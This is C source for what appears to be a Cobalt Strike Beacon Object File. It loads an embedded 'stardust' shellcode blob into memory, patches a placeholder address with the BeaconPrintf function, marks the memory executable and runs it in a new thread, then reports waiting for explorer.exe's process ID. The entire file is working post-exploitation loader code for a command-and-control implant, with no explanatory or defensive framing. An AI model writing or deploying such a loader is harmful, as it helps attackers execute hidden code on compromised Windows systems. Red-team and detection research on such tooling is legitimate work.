#include <windows.h>
#include <synchapi.h>
#include <winnt.h>
#include <winternl.h>
#include <tlhelp32.h>
#include "stardust.h"
#include "beacon.h"

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$VirtualProtect(LPVOID, SIZE_T, DWORD, PDWORD);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$VirtualFree(LPVOID, SIZE_T, DWORD);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT int __cdecl MSVCRT$memcmp(const void*, const void*, SIZE_T);
DECLSPEC_IMPORT PVOID __cdecl MSVCRT$memcpy(PVOID, PVOID, SIZE_T);

void my_memcpy(BYTE* dest, const BYTE* src, size_t size)
{
    BYTE* p1 = dest;
    const BYTE* p2 = src;
    
    for (size_t i = 0; i < size; i++){
        p1[i] = p2[i];
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Memory copy.");
}

BOOL PathAddr(unsigned char* buffer, unsigned int buff_len, PVOID new_value, char* template)
{
    for (size_t i = 0; i < buff_len; i++){
        if (MSVCRT$memcmp(&buffer[i], template, sizeof(PVOID)) == 0) {
            memcpy(&buffer[i], &new_value, sizeof(PVOID));

            return TRUE;
        }
    }

    return FALSE;
}

void go(char* args, int len)
{
    PVOID pStardust = KERNEL32$VirtualAlloc(NULL, stardust_len, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);

    if (pStardust == NULL) {
        BeaconPrintf(CALLBACK_ERROR, "Error in allocating memory.");
        return;
    }

    my_memcpy(pStardust, stardust, stardust_len);

    DWORD po = 0;

    if (!PathAddr(pStardust, stardust_len, BeaconPrintf, "AAAAAAAA")){
        BeaconPrintf(CALLBACK_ERROR, "Error in changing bytes.");
        return;
    }

    if (!KERNEL32$VirtualProtect(pStardust, stardust_len, PAGE_EXECUTE_READ, &po)){
        BeaconPrintf(CALLBACK_ERROR, "Error in changing permissions.");
        KERNEL32$VirtualFree(pStardust, 0, MEM_RELEASE);
        return;
    }

    HANDLE pThread = KERNEL32$CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)pStardust, NULL, 0, NULL);

    if (pThread == NULL){
        BeaconPrintf(CALLBACK_ERROR, "Error in creating thread.");
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] Thread create, waiting for explorer.exe PID.");
}